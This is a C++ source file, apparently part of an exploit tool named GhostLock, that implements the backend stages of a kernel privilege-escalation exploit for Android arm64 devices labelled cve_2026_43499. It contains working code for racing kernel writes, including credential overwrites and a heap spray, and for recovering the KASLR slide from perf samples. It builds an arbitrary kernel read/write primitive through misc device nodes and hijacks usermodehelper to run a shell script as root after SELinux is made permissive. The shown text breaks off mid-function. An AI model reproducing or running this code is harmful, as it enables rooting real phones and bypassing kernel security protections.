/*
 * GhostLock — cve_2026_43499 backend procedure (Batch 4, D1=B).
 *
 * The setup stage, the W1-W3 step sequence and the shared write/retry
 * primitives moved out of the retired ExploitProcedure. The middleware policy
 * is a template parameter: route hooks are direct static calls on `Middleware`
 * (Batch 4 review P1-B), so the catalogued middleware each instantiate their
 * own backend code. The body is otherwise unchanged: same statements, same
 * order, same log text.
 */

#include "session/backend/cve_2026_43499_backend.hpp"

#include <cstdio>
#include <cstring>
#include <thread>

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/target.h"
#include "kernelsnitch/utils.h"
#include "profile/accessors.hpp"
#include "race/threads.hpp"
#include "route/route_api.hpp"
#include "route/route_middleware.hpp"
#include "route/route_policy.hpp"
#include "session/carrier_nodes.h"
#include "session/handoff_probe.hpp"
#include "session/umh_handoff.h"
#include "session/victim_process.hpp"
#include "support/cpu_affinity.hpp"
#include "support/cpu_alloc.h"
#include "support/cpu_facts.h"
#include "support/decls.hpp"
#include "support/fatal_error.hpp"
#include "support/native_resource.hpp"
#include "support/run_state.hpp"
#include "support/trace_slide.h"
#include "vrko/vrko_tag.h"

#include <fcntl.h>
#include <poll.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <unistd.h>

#include <array>
#include <atomic>
#include <climits>
#include <cstdint>
#include <limits>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <optional>
#include <string>
#include <string_view>
#include <utility>
#include <vector>

namespace ghostlock::session::backend {
    namespace {
        /* The /proc/modules probe and its name sanitisation live in the shared
         * vr.ko policy (src/core/vrko/vrko_tag.c), so the timer tool reads the
         * module list with exactly the same rule. `present` replaces the old
         * `needed`; an unreadable file still means "assume loaded". */
        using VrProbe = vrko_probe;

        /* Copy the loaded module's file and a small manifest into the app's run
         * folder, which the exporter zips whole. Best effort by design: every
         * failure is logged and recorded in the manifest, never fatal. The read
         * runs at W2, after W1 made SELinux permissive, so a 0644 vendor file
         * is readable without root; an unreadable file is a manifest entry, not
         * a stopped run. */
        void capture_vr_module(const VrProbe &probe, const std::string &run_dir) {
            if (run_dir.empty()) return;
            const std::string manifest_path = run_dir + "/vr-module.txt";
            FILE *manifest = fopen(manifest_path.c_str(), "w");
            if (manifest != nullptr) {
                fprintf(manifest, "module=%s\n", probe.name);
                fprintf(manifest, "probe_readable=%d\n", probe.readable);
                fprintf(manifest, "probe_needed=%d\n", probe.present);
            }
            if (!probe.name[0]) {
                if (manifest != nullptr) fprintf(manifest, "result=no-name\n");
                if (manifest != nullptr) fclose(manifest);
                return;
            }
            static const char *const dirs[] = {
                "/vendor/lib/modules", "/vendor_dlkm/lib/modules",
                "/lib/modules", "/system/lib/modules",
            };
            static const char *const suffixes[] = {".ko", ".ko.xz", ".ko.gz", ".ko.zst"};
            /* /proc/modules spells '-' as '_'; vendor files sometimes keep the
             * hyphen, so try both spellings. */
            char alt[sizeof(probe.name)] = {};
            snprintf(alt, sizeof(alt), "%s", probe.name);
            for (size_t i = 0; alt[i] != '\0'; i++) {
                if (alt[i] == '_') alt[i] = '-';
            }
            const char *const names[] = {probe.name, alt};

            constexpr long long kMaxBytes = 16LL * 1024 * 1024;
            char source[PATH_MAX] = {};
            const char *suffix = nullptr;
            int32_t fd = -1;
            for (const char *dir : dirs) {
                for (const char *name : names) {
                    for (const char *candidate_suffix : suffixes) {
                        char path[PATH_MAX];
                        const int n = snprintf(path, sizeof(path), "%s/%s%s", dir, name,
                                               candidate_suffix);
                        if (n <= 0 || static_cast<size_t>(n) >= sizeof(path)) continue;
                        /* Symlinks are allowed: /vendor/lib/modules is
                         * sometimes a link into /vendor_dlkm, and the name is
                         * kernel-supplied and sanitised above. */
                        fd = open(path, O_RDONLY | O_CLOEXEC);
                        if (fd < 0) continue;
                        snprintf(source, sizeof(source), "%s", path);
                        suffix = candidate_suffix;
                        break;
                    }
                    if (fd >= 0) break;
                }
                if (fd >= 0) break;
            }
            if (fd < 0) {
                if (manifest != nullptr) {
                    fprintf(manifest, "result=not-found\n");
                    fprintf(manifest, "dirs=/vendor/lib/modules,/vendor_dlkm/lib/modules,"
                                      "/lib/modules,/system/lib/modules\n");
                    fprintf(manifest, "suffixes=.ko,.ko.xz,.ko.gz,.ko.zst\n");
                    fclose(manifest);
                }
                pr_info("vr.ko module: %s not found in the vendor module dirs\n", probe.name);
                return;
            }
            struct stat st{};
            if (fstat(fd, &st) != 0 || !S_ISREG(st.st_mode) || st.st_size <= 0 ||
                static_cast<long long>(st.st_size) > kMaxBytes) {
                if (manifest != nullptr) {
                    fprintf(manifest, "source=%s\n", source);
                    fprintf(manifest, "bytes=%lld\n", static_cast<long long>(st.st_size));
                    fprintf(manifest, "result=rejected-size-or-type\n");
                    fclose(manifest);
                }
                pr_warning("vr.ko module: %s rejected (bytes=%lld)\n", source,
                           static_cast<long long>(st.st_size));
                close(fd);
                return;
            }
            char dst[PATH_MAX];
            const int dst_len =
                    snprintf(dst, sizeof(dst), "%s/vr-module%s", run_dir.c_str(), suffix);
            if (dst_len <= 0 || static_cast<size_t>(dst_len) >= sizeof(dst)) {
                if (manifest != nullptr) {
                    fprintf(manifest, "source=%s\nresult=dst-path-too-long\n", source);
                    fclose(manifest);
                }
                close(fd);
                pr_warning("vr.ko module: run folder path too long\n");
                return;
            }
            const int32_t out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
            if (out < 0) {
                if (manifest != nullptr) {
                    fprintf(manifest, "source=%s\nresult=open-dst-failed\n", source);
                    fclose(manifest);
                }
                pr_warning("vr.ko module: cannot create %s\n", dst);
                close(fd);
                return;
            }
            std::array<char, 65536> buffer{};
            long long total = 0;
            bool ok = true;
            for (;;) {
                const ssize_t got = read(fd, buffer.data(), buffer.size());
                if (got < 0) {
                    ok = false;
                    break;
                }
                if (got == 0) break;
                size_t off = 0;
                while (off < static_cast<size_t>(got)) {
                    const ssize_t put =
                            write(out, buffer.data() + off, static_cast<size_t>(got) - off);
                    if (put <= 0) {
                        ok = false;
                        break;
                    }
                    off += static_cast<size_t>(put);
                }
                if (!ok) break;
                total += got;
                if (total > kMaxBytes) {
                    ok = false;
                    break;
                }
            }
            close(fd);
            if (ok) (void) fsync(out);
            close(out);
            if (!ok) {
                unlink(dst);
                if (manifest != nullptr) {
                    fprintf(manifest, "source=%s\nresult=copy-failed\n", source);
                    fclose(manifest);
                }
                pr_warning("vr.ko module: copy from %s failed\n", source);
                return;
            }
            if (manifest != nullptr) {
                fprintf(manifest, "source=%s\n", source);
                fprintf(manifest, "bytes=%lld\n", total);
                fprintf(manifest, "result=ok\n");
                fflush(manifest);
                (void) fsync(fileno(manifest));
                fclose(manifest);
            }
            pr_info("vr.ko module: copied %s (%lld bytes) -> %s\n", source, total, dst);
        }

        /* Shared write/retry sequence. */
        template <class M>
        Status retry_write_stage(
            ExploitSession &session,
            const char *stage,
            uintptr_t target,
            int32_t mode,
            uint32_t attempts,
            useconds_t settle_usec,
            write_stage_verify_fn verify,
            void *context,
            int32_t leaf,
            const memory::WriteRequest *post_write = nullptr,
            const char *post_stage = nullptr,
            write_stage_pre_write_fn pre_write = nullptr) {

            /* no attempt can move a target that is wrong by construction, and the
             * stage belongs in the log with the address rather than the route */
            if (!attack::in_direct_map(target)) {
                pr_warning("%s: target 0x%016zx is outside the direct map, not attempting\n", stage, target);
                return false;
            }

            const auto request = memory::WriteRequest::make(target, static_cast<memory::WriteMode>(mode), leaf != 0);

            for (uint32_t attempt = 1; attempt <= attempts; attempt++) {
                /* Timestamped: the retry ladder is the only place a remote log
                 * can show HOW LONG a stage took, not merely whether it landed.
                 * A device that needs attempt 9 is timing-marginal; one that
                 * lands on attempt 1 is not, and the count alone cannot tell
                 * the two apart from a log. */
                pr_info("[T+%.0fms] %s attempt %u/%u\n", attack::timer_ms(), stage,
                        attempt, attempts);

                /* the previous attempt's write can land after its verify read; check
                 * before paying for another heap spray */
                if (attempt > 1) {
                    const int32_t early = verify(context);
                    if (early > 0) {
                        return true;
                    }
                    if (early < 0) {
                        pr_warning("[T+%.0fms] %s attempt %u: the target is gone; "
                                   "not retrying\n", attack::timer_ms(), stage, attempt);
                        return false;
                    }
                }
                if (attempt == 1) {
                    attack::slab_drain();
                }
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    if (!M::w2_fast_repair_prebuild(session)) return false;
                }
                if (pre_write != nullptr) {
                    (void) pre_write(context);
                }
                Status routed = Cve2026_43499Policy::template attack_write<M>(session, request, stage);
                if (!routed) {
                    support::discard_prebuilt_page();
                    pr_warning("[T+%.0fms] %s attempt %u: route failed; backing off\n",
                               attack::timer_ms(), stage, attempt);
                    usleep(100000);
                    continue;
                }
                if (static_cast<memory::WriteMode>(mode) == memory::WriteMode::Credential) {
                    if (!M::w2_fast_repair_activate(session)) return false;
                }
                if (post_write) {
                    /* The route's own second store landed on a field this stage
                     * reads back (see docs/analysis/w2-anchored-cred-repair-plan.md);
                     * repair it with a leaf write before the verify. A missed
                     * repair is retried from the top like a missed write. */
                    if (!Cve2026_43499Policy::template attack_write<M>(
                            session, *post_write, post_stage ? post_stage : stage)) {
                        support::discard_prebuilt_page();
                        pr_warning("[T+%.0fms] %s attempt %u: post-write repair "
                                   "missed; backing off\n",
                                   attack::timer_ms(), stage, attempt);
                        usleep(100000);
                        continue;
                    }
                }
                if (settle_usec) usleep(settle_usec);
                const int32_t verified = verify(context);
                if (verified > 0) return true;
                if (verified < 0) {
                    pr_warning("[T+%.0fms] %s attempt %u: the target is gone; "
                               "not retrying\n", attack::timer_ms(), stage, attempt);
                    return false;
                }
                /* The route returned without error but the write is not there.
                 * This used to fall through in silence, so the next line in the
                 * log was "attempt N+1" -- indistinguishable from a route that
                 * never ran at all. Telling those two apart is most of what
                 * makes a log from someone else's phone readable, and the
                 * distinction is the one that separates "the race missed its
                 * window" from "the race never got one". */
                pr_warning("[T+%.0fms] %s attempt %u: route returned clean but the "
                           "write did not verify\n", attack::timer_ms(), stage, attempt);
                usleep(50000);
            }
            /* the last write can land after its verify read */
            return verify(context) > 0;
        }

        /* --- KDP-safe stage ------------------------------------------------
         * Replaces W2+W3 when the profile carries the extractor's `umh.*`
         * facts. The chain is: perf-sampled slide -> three comm threads +
         * a pty -> the argv array and forged completion in the profile's
         * page-free scratch window -> the static host's subprocess_info
         * fields (func last) -> the host's trigger -> the helper executes
         * "/system/bin/sh -c '. /dev/pts/N'" as root -> the script writes the
         * marker and restores SELinux -> the host fields are restored.
         *
         * Nothing here writes a credential, a page, a heap object, or the
         * protected rodata. The only value writes are mapped pointers (or
         * zero); the route's Value mode is the vehicle. */
        struct UmhCommTask {
            std::atomic<uintptr_t> task{0};
            std::atomic<int32_t> done{0};
            std::atomic<bool> stop{false};
        };

        template <class M>
        bool umh_write(ExploitSession &session, uintptr_t target, uintptr_t value,
                       const char *desc) {
            if (target == 0) {
                pr_warning("umh stage: %s target is null\n", desc);
                return false;
            }
            const memory::WriteRequest request =
                    value ? memory::WriteRequest::make_value(target, value)
                          : memory::WriteRequest::make(
                                    target, memory::WriteMode::Zero, 1);
            for (int32_t attempt = 0; attempt < 3; attempt++) {
                if (Cve2026_43499Policy::attack_write<M>(session, request, desc)) {
                    pr_info("[T+%.0fms] umh %s ok\n", attack::timer_ms(), desc);
                    return true;
                }
                support::discard_prebuilt_page();
                usleep(100000);
            }
            pr_warning("umh stage: %s write failed after 3 attempts\n", desc);
            return false;
        }

        /* Fail closed on a missing fact: has_umh() guarantees every one of
         * these, but clang-tidy cannot see across the predicate. The guard is
         * local so the checked access is explicit. */
        template <class T>
        T required(const std::optional<T> &value) {
            if (!value.has_value()) {
                pr_error("umh stage: required fact missing; aborting\n");
                std::abort();
            }
            return *value;
        }

        /* The carrier's two fds speak the protocol the QEMU gate exercised
         * (external/port/kdp-carrier-qemu/): D.data = &C.data, so a write to
         * fdD retargets C.data; a write to fdC stores at C.data, and a read of
         * fdC returns *(C.data) through simple_attr_read + debugfs_u64_get. */
        bool carrier_fd_write(int32_t fd, uintptr_t value) {
            char buf[32];
            const int32_t n = snprintf(buf, sizeof(buf), "0x%zx\n",
                                       static_cast<size_t>(value));
            if (n <= 0 || static_cast<size_t>(n) >= sizeof(buf)) return false;
            /* Lab diagnostic: syscall-level trace of the engine writes, so a
             * panic inside one is attributable (GHOSTLOCK_LAB_ENGINE_TRACE). */
            const bool lab = getenv("GHOSTLOCK_LAB_ENGINE_TRACE") != nullptr;
            if (lab) {
                pr_info("lab: engine fd_write begin fd=%d value=0x%zx\n", fd,
                        static_cast<size_t>(value));
                fflush(stdout);
            }
            const ssize_t w = write(fd, buf, static_cast<size_t>(n));
            if (lab) {
                pr_info("lab: engine fd_write done fd=%d ret=%zd errno=%d\n", fd, w,
                        errno);
                fflush(stdout);
            }
            return w == n;
        }

        bool carrier_write(int32_t fd_c, int32_t fd_d, uintptr_t target,
                           uintptr_t value) {
            return carrier_fd_write(fd_d, target) && carrier_fd_write(fd_c, value);
        }

        bool carrier_read(int32_t fd_c, int32_t fd_d, uintptr_t address,
                          uintptr_t *out) {
            const bool lab = getenv("GHOSTLOCK_LAB_ENGINE_TRACE") != nullptr;
            if (!carrier_fd_write(fd_d, address)) return false;
            if (lseek(fd_c, 0, SEEK_SET) != 0) return false;
            char buf[64];
            if (lab) {
                pr_info("lab: engine read begin fd=%d\n", fd_c);
                fflush(stdout);
            }
            const ssize_t n = read(fd_c, buf, sizeof(buf) - 1);
            if (lab) {
                pr_info("lab: engine read done n=%zd errno=%d\n", n, errno);
                fflush(stdout);
            }
            if (n <= 0) return false;
            buf[n] = 0;
            *out = static_cast<uintptr_t>(strtoull(buf, nullptr, 16));
            return true;
        }

        /* Two major-10 nodes the engine can open, with distinct minors. The
         * carrier needs them because misc_open returns the first minor match:
         * two opens of one node both bind C, so fd_d must be opened on a
         * second node that D shadows.
         *
         * Selection source, in order:
         *  1. GHOSTLOCK_LAB_CARRIER_NODES (lab only; strict, fail closed);
         *  2. the optional devices.<id>.umh_carrier_nodes override (tried
         *     first; an unusable override falls back to selection);
         *  3. exploit-time selection: enumerate /dev post-W1 (SELinux is
         *     permissive then), hide the known-hot names and their minors,
         *     skip DAC-unopenable nodes, and probe candidates until two
         *     distinct-minor nodes open. The pair is a runtime fact (minors
         *     change across boots), so this is the normal path. */
        void log_pair_error(carrier_nodes::PairError error, const char *first,
                            const char *second, const char *bad_path,
                            int error_number, uint32_t shared_minor,
                            bool refusing) {
            const char *suffix = refusing ? "; refusing the stage" : "";
            switch (error) {
            case carrier_nodes::PairError::NotAbsolute:
                pr_error("umh stage: carrier-node pair must be two absolute "
                         "paths%s\n", suffix);
                break;
            case carrier_nodes::PairError::NotMajor10:
                pr_error("umh stage: carrier node %s is not a major-10 char "
                         "device%s\n", bad_path != nullptr ? bad_path : "?",
                         suffix);
                break;
            case carrier_nodes::PairError::NotOpenable:
                pr_error("umh stage: carrier node %s not openable errno=%d%s\n",
                         bad_path != nullptr ? bad_path : "?", error_number,
                         suffix);
                break;
            case carrier_nodes::PairError::SameMinor:
                pr_error("umh stage: carrier nodes %s and %s share minor %u%s\n",
                         first != nullptr ? first : "?",
                         second != nullptr ? second : "?", shared_minor,
                         suffix);
                break;
            case carrier_nodes::PairError::None:
                break;
            }
        }

        bool probe_carrier_nodes(const char **path, uint32_t *minor_out,
                                 const char **path2, uint32_t *minor2_out) {
            static char selected_paths[2][256];
            memset(selected_paths, 0, sizeof(selected_paths));
            const char *lab_nodes = getenv("GHOSTLOCK_LAB_CARRIER_NODES");
            if (lab_nodes != nullptr && lab_nodes[0] != 0) {
                if (strlen(lab_nodes) >= sizeof(selected_paths[0])) {
                    pr_error("umh stage: GHOSTLOCK_LAB_CARRIER_NODES is too "
                             "long; refusing the stage\n");
                    return false;
                }
                memcpy(selected_paths[0], lab_nodes, strlen(lab_nodes) + 1);
                char *sep = strchr(selected_paths[0], ':');
                if (sep == nullptr || sep == selected_paths[0] || sep[1] == 0) {
                    pr_error("umh stage: GHOSTLOCK_LAB_CARRIER_NODES must be "
                             "p1:p2; refusing the stage\n");
                    return false;
                }
                *sep = 0;
                if (strlen(sep + 1) >= sizeof(selected_paths[1])) {
                    pr_error("umh stage: GHOSTLOCK_LAB_CARRIER_NODES second "
                             "path is too long; refusing the stage\n");
                    return false;
                }
                memcpy(selected_paths[1], sep + 1, strlen(sep + 1) + 1);
                uint32_t first_minor = 0;
                uint32_t second_minor = 0;
                const char *bad_path = nullptr;
                int error_number = 0;
                const auto error = carrier_nodes::validate_pair(
                        selected_paths[0], selected_paths[1], &first_minor,
                        &second_minor, &bad_path, &error_number);
                if (error != carrier_nodes::PairError::None) {
                    log_pair_error(error, selected_paths[0], selected_paths[1],
                                   bad_path, error_number, first_minor, true);
                    return false;
                }
                *path = selected_paths[0];
                *minor_out = first_minor;
                *path2 = selected_paths[1];
                *minor2_out = second_minor;
                return true;
            }
            const auto &nodes = g_exploit_session.profile.umh_carrier_nodes();
            if (nodes.size() == 2 &&
                nodes[0].size() < sizeof(selected_paths[0]) &&
                nodes[1].size() < sizeof(selected_paths[1])) {
                memcpy(selected_paths[0], nodes[0].c_str(), nodes[0].size() + 1);
                memcpy(selected_paths[1], nodes[1].c_str(), nodes[1].size() + 1);
                uint32_t first_minor = 0;
                uint32_t second_minor = 0;
                const char *bad_path = nullptr;
                int error_number = 0;
                const auto error = carrier_nodes::validate_pair(
                        selected_paths[0], selected_paths[1], &first_minor,
                        &second_minor, &bad_path, &error_number);
                if (error == carrier_nodes::PairError::None) {
                    *path = selected_paths[0];
                    *minor_out = first_minor;
                    *path2 = selected_paths[1];
                    *minor2_out = second_minor;
                    pr_info("umh stage: carrier nodes from profile override\n");
                    return true;
                }
                pr_warning("umh stage: profile carrier-node override unusable "
                           "(error=%d); selecting at run time\n",
                           static_cast<int32_t>(error));
                memset(selected_paths, 0, sizeof(selected_paths));
            }
            carrier_nodes::Selection selection;
            if (!carrier_nodes::select_runtime("/dev", &selection) ||
                selection.first.size() >= sizeof(selected_paths[0]) ||
                selection.second.size() >= sizeof(selected_paths[1])) {
                pr_error("umh stage: need two app-openable major-10 misc nodes "
                         "with distinct minors; candidates=%zu usable=%zu "
                         "tried=%d; refusing the stage\n",
                         selection.candidates, selection.usable,
                         selection.tried);
                return false;
            }
            memcpy(selected_paths[0], selection.first.c_str(),
                   selection.first.size() + 1);
            memcpy(selected_paths[1], selection.second.c_str(),
                   selection.second.size() + 1);
            uint32_t chosen_first = selection.first_minor;
            uint32_t chosen_second = selection.second_minor;
            const char *source = "automatic";
            /* Post-W1 interactive confirmation: after W1 SELinux is permissive,
             * so the app can show the real /dev candidates. The automatic pair
             * is the preselect hint and the fail-safe default: timeout, EOF, a
             * malformed reply or an unusable pick all keep it. */
            if (support::run_state::enabled()) {
                const auto reply = support::run_state::request_carrier_nodes(
                        selection.first, selection.second);
                if (reply.pick) {
                    uint32_t pick_first_minor = 0;
                    uint32_t pick_second_minor = 0;
                    const char *bad_path = nullptr;
                    int error_number = 0;
                    const auto error = carrier_nodes::validate_pair(
                            reply.first.c_str(), reply.second.c_str(),
                            &pick_first_minor, &pick_second_minor, &bad_path,
                            &error_number);
                    if (error != carrier_nodes::PairError::None) {
                        pr_warning("umh stage: app carrier-node selection "
                                   "unusable (error=%d); using automatic pair\n",
                                   static_cast<int32_t>(error));
                    } else if (carrier_nodes::is_hidden_choice(
                                       reply.first.c_str(), pick_first_minor) ||
                               carrier_nodes::is_hidden_choice(
                                       reply.second.c_str(), pick_second_minor)) {
                        pr_warning("umh stage: app carrier-node selection names "
                                   "a known-hot node; using automatic pair\n");
                    } else if (reply.first.size() >= sizeof(selected_paths[0]) ||
                               reply.second.size() >= sizeof(selected_paths[1])) {
                        pr_warning("umh stage: app carrier-node selection path "
                                   "too long; using automatic pair\n");
                    } else {
                        memcpy(selected_paths[0], reply.first.c_str(),
                               reply.first.size() + 1);
                        memcpy(selected_paths[1], reply.second.c_str(),
                               reply.second.size() + 1);
                        chosen_first = pick_first_minor;
                        chosen_second = pick_second_minor;
                        source = "app selection";
                    }
                } else {
                    pr_info("umh stage: carrier-node prompt answered auto or "
                            "timed out; using automatic pair\n");
                }
            }
            *path = selected_paths[0];
            *minor_out = chosen_first;
            *path2 = selected_paths[1];
            *minor2_out = chosen_second;
            pr_info("umh stage: carrier nodes from %s "
                    "(major-10 candidates=%zu, usable=%zu, tried=%d)\n",
                    source, selection.candidates, selection.usable,
                    selection.tried);
            return true;
        }

        /* misc_proc_show() walks misc_list and prints minor+name only -- no
         * open, no fops dereference, so it is safe against a list the insert
         * just changed. After W1 SELinux is permissive, so the app may read it
         * (measured on the diting: the AVC is logged with permissive=1). A
         * parking insert that missed stores nothing (the [11] store needs our
         * owner = fake_task|1), so the head is unchanged and the read is safe;
         * a head equal to C's minor therefore means our page was delivered. */
        bool carrier_head_minor(int32_t *minor_out) {
            int fd = open("/proc/misc", O_RDONLY | O_CLOEXEC);
            if (fd < 0) return false;
            char buf[256];
            const ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) return false;
            buf[n] = 0;
            char *end = nullptr;
            const long value = strtol(buf, &end, 10);
            if (end == buf) return false;
            *minor_out = static_cast<int32_t>(value);
            return true;
        }

        /* The delivery probe's read channel: `/proc/sys/kernel/random/poolsize`
         * is a read-only (0444) proc_dointvec entry in the pure-file leaf
         * table `random_table`, which is registered in place (the base
         * `kern_table` file entries are copied at boot and unreadable to a
         * write), so the read is one inline 32-bit load from whatever its
         * `data` points at. */
        bool read_delivery_sysctl(int32_t *value_out) {
            const int fd = open("/proc/sys/kernel/random/poolsize", O_RDONLY | O_CLOEXEC);
            if (fd < 0) return false;
            char buf[64];
            const ssize_t n = read(fd, buf, sizeof(buf) - 1);
            close(fd);
            if (n <= 0) return false;
            buf[n] = 0;
            char *end = nullptr;
            const long value = strtol(buf, &end, 10);
            if (end == buf) return false;
            *value_out = static_cast<int32_t>(value);
            return true;
        }

        /* One random sentinel per attempt: a stale payload from an earlier
         * attempt carries a different value, and zero is refused so a zeroed
         * page cannot read as delivered. */
        uint32_t delivery_sentinel() {
            uint32_t value = 0;
            if (syscall(SYS_getrandom, &value, sizeof(value), 0) !=
                static_cast<long>(sizeof(value))) {
                struct timespec ts{};
                clock_gettime(CLOCK_MONOTONIC, &ts);
                value = static_cast<uint32_t>(ts.tv_nsec) ^
                        (static_cast<uint32_t>(ts.tv_sec) << 12) ^
                        (static_cast<uint32_t>(getpid()) << 16);
            }
            if (value == 0 || value == 65536) value ^= 0x5bd1e995U;
            return value;
        }

        /* K probe writes per carrier attempt (operator decision 2026-12-12):
         * a write miss is a safe false negative and a delivered page is worth
         * retrying on. */
        constexpr int32_t kDeliveryProbeAttempts = 3;

        /* Recover the 2 MB text slide from the sampled IPs. Every sampled IP
         * is inside text; one of the profile's slide symbols is in the same
         * function, so `ip - symbol_offset` masked down to its 2 MB page is
         * the text base (or one page above when the function crosses the
         * boundary, hence the second candidate). The true base collects a
         * vote from every sample; a shifted one does not. */
        bool umh_derive_slide(const profile::UmhFacts &umh,
                              const attack::PerfProbe &probe, uintptr_t link_base,
                              uintptr_t phys_low21, uintptr_t *slide_out) {
            if (probe.ip_count <= 0) {
                pr_warning("umh stage: no perf IP samples\n");
                return false;
            }
            if ((link_base & 0x1fffffU) != 0) {
                pr_warning("umh stage: link base 0x%016zx is not 2 MB aligned\n",
                           link_base);
                return false;
            }
            std::array<uint64_t, 6> offsets{};
            int32_t no = 0;
            const auto take = [&](const std::optional<uint64_t> &value) {
                if (value.has_value() && no < static_cast<int32_t>(offsets.size())) {
                    offsets[static_cast<size_t>(no++)] = *value;
                }
            };
            take(umh.slide.getpid);
            take(umh.slide.el0_svc_common);
            take(umh.slide.syscall_trace_enter);
            take(umh.slide.invoke_syscall);
            take(umh.slide.do_el0_svc);
            take(umh.slide.el0t_64_sync_handler);
            if (no == 0) {
                pr_warning("umh stage: the profile carries no slide symbol\n");
                return false;
            }
            struct Vote {
                uintptr_t base;
                int32_t count;
            };
            std::array<Vote, 64> votes{};
            int32_t nv = 0;
            const auto add = [&](uintptr_t base) {
                for (int32_t i = 0; i < nv; i++) {
                    if (votes[static_cast<size_t>(i)].base == base) {
                        votes[static_cast<size_t>(i)].count++;
                        return;
                    }
                }
                if (nv < static_cast<int32_t>(votes.size())) {
                    votes[static_cast<size_t>(nv)].base = base;
                    votes[static_cast<size_t>(nv)].count = 1;
                    nv++;
                }
            };
            for (int32_t i = 0; i < probe.ip_count; i++) {
                const uint64_t ip = probe.ips[static_cast<size_t>(i)];
                for (int32_t j = 0; j < no; j++) {
                    if (ip < offsets[static_cast<size_t>(j)]) continue;
                    /* The true base is 2 MB aligned, so an IP sampled inside
                     * the function gives exactly `ip - symbol_offset`; no
                     * page-boundary alternative exists. Voting the lower
                     * 2 MB page as well (the old rule) made every correct
                     * sample vote twice and let noise decide the tie: the
                     * diting run landed 2 MB low, proven by the kernel's own
                     * misc_list ADRP (0xffffffd27eca7ea0 - 0x28a7ea0 =
                     * 0xffffffd27c400000 against the derived 0xffffffd27c200000).
                     *
                     * Gate the vote on the sample actually being in function
                     * j: in-function the residual is the sample's distance
                     * from that function's entry (bytes), while a cross-pair
                     * leaves 2 MB minus the inter-function gap. Without it,
                     * 6.6's four adjacent syscall-path offsets
                     * (syscall_trace_enter 0x1b10c, do_el0_svc 0x2a97c,
                     * el0_svc_common 0x2a9a4, invoke_syscall 0x2aaac) made
                     * every sample in a lower function vote for the 2 MB page
                     * BELOW the true base against each higher sibling; those
                     * cross-votes outnumbered the self-votes and both sampled
                     * OnePlus boots voted 2 MB low. 64 KiB sits far above
                     * these entry functions and far below any cross-pair.
                     *
                     * `phys_low21` is the physical misalignment folded into
                     * arm64 x23 (`slide & 0x1fffff`): the runtime IP includes
                     * it, so a true sample's residual is
                     * `phys_low21 + offset_within_function`. Account for it
                     * when a trace slide is known; with 0 the old rule holds. */
                    const uint64_t delta = ip - offsets[static_cast<size_t>(j)];
                    const uintptr_t base =
                            static_cast<uintptr_t>(delta) &
                            ~static_cast<uintptr_t>(0x1fffffU);
                    const uint64_t residual = delta - static_cast<uint64_t>(base);
                    if (residual < static_cast<uint64_t>(phys_low21) ||
                        residual - static_cast<uint64_t>(phys_low21) >= 0x10000ULL) {
                        continue;
                    }
                    add(base);
                }
            }
            int32_t best = -1;
            int32_t best_count = 0;
            for (int32_t i = 0; i < nv; i++) {
                if (votes[static_cast<size_t>(i)].count > best_count) {
                    best_count = votes[static_cast<size_t>(i)].count;
                    best = i;
                }
            }
            if (best < 0 || best_count < 2) {
                pr_warning("umh stage: no slide vote (best %d/%d IPs)\n", best_count,
                           probe.ip_count);
                return false;
            }
            const uintptr_t base = votes[static_cast<size_t>(best)].base;
            if (base < link_base || ((base - link_base) & 0x1fffffU) != 0) {
                pr_warning("umh stage: slide candidate 0x%016zx is not above the "
                           "link base 0x%016zx\n",
                           base, link_base);
                return false;
            }
            *slide_out = base - link_base;
            pr_info("umh stage: slide 0x%zx from %d IPs (base 0x%016zx)\n",
                    *slide_out, best_count, base);
            return true;
        }

        template <class M>
        StageResult umh_stage(ExploitSession &session, VictimChain &chain) {
            (void)chain;
            const profile::TargetProfile &profile = session.profile;
            const profile::UmhFacts &umh = profile.umh();
            if (!profile.has_umh()) return StageResult::Failed;
            const auto scratch = profile.w1_scratch_image();
            if (!scratch.has_value()) {
                pr_warning("umh stage: the profile has no page-free scratch region\n");
                return StageResult::Failed;
            }
            constexpr uint64_t kArgvOff = 0x200;
            constexpr uint64_t kCompOff = 0x300;
            const uintptr_t kimage = kernel::KIMAGE_TEXT_BASE;
            const auto data_alias = [&](uint64_t image_offset) -> uintptr_t {
                return session.addresses.data_alias(
                        kimage + static_cast<uintptr_t>(image_offset));
            };
            const uintptr_t link_base =
                    static_cast<uintptr_t>(static_cast<int64_t>(kimage) +
                                           required(umh.text_base_delta));
            const uintptr_t argv_alias = data_alias(*scratch + kArgvOff);
            const uintptr_t comp_alias = data_alias(*scratch + kCompOff);
            if (argv_alias == 0 || comp_alias == 0) {
                pr_warning("umh stage: scratch aliases unresolved\n");
                return StageResult::Failed;
            }

            /* Lab hook (QEMU guest, nokaslr): the TCG guest's perf samples do
             * not yield the comm task vote, and its page-free anchor route is
             * crash-prone, so the lab skips the pty/comm/slide construction and
             * uses the link base as text_base. The insert and the carrier are
             * what the harness measures. Never set outside a lab guest. */
            const bool lab_insert_only = [] {
                const char *v = getenv("GHOSTLOCK_LAB_UMH_INSERT_ONLY");
                return v != nullptr && v[0] == '1';
            }();
            /* Lab lever (QEMU TCG host, 2026-12-21): TCG runs the 500k-getpid
             * perf probe in slightly over the product's 2 s comm wait (100 x
             * 20 ms). GHOSTLOCK_LAB_COMM_WAIT_ITERS=<n> widens only that wait,
             * so the full product comm/pty path can complete in the guest.
             * Never set by the product; the route timing window is unchanged. */
            const int32_t comm_wait_iters = [] {
                const char *v = getenv("GHOSTLOCK_LAB_COMM_WAIT_ITERS");
                const int n = v != nullptr ? atoi(v) : 0;
                return n > 100 && n <= 3000 ? n : 100;
            }();
            if (comm_wait_iters != 100)
                pr_info("lab: comm wait iters=%d\n", comm_wait_iters);

            /* Carrier-node selection runs right after W1 (SELinux permissive)
             * and before any pty/perf/page/route state, so an interactive
             * confirmation holds no live race state. */
            const char *carrier_path = nullptr;
            const char *carrier_path2 = nullptr;
            uint32_t carrier_minor = 0;
            uint32_t carrier_minor2 = 0;
            if (!probe_carrier_nodes(&carrier_path, &carrier_minor,
                                     &carrier_path2, &carrier_minor2)) {
                pr_warning("umh stage: need two app-openable major-10 misc "
                           "nodes with distinct minors\n");
                return StageResult::Failed;
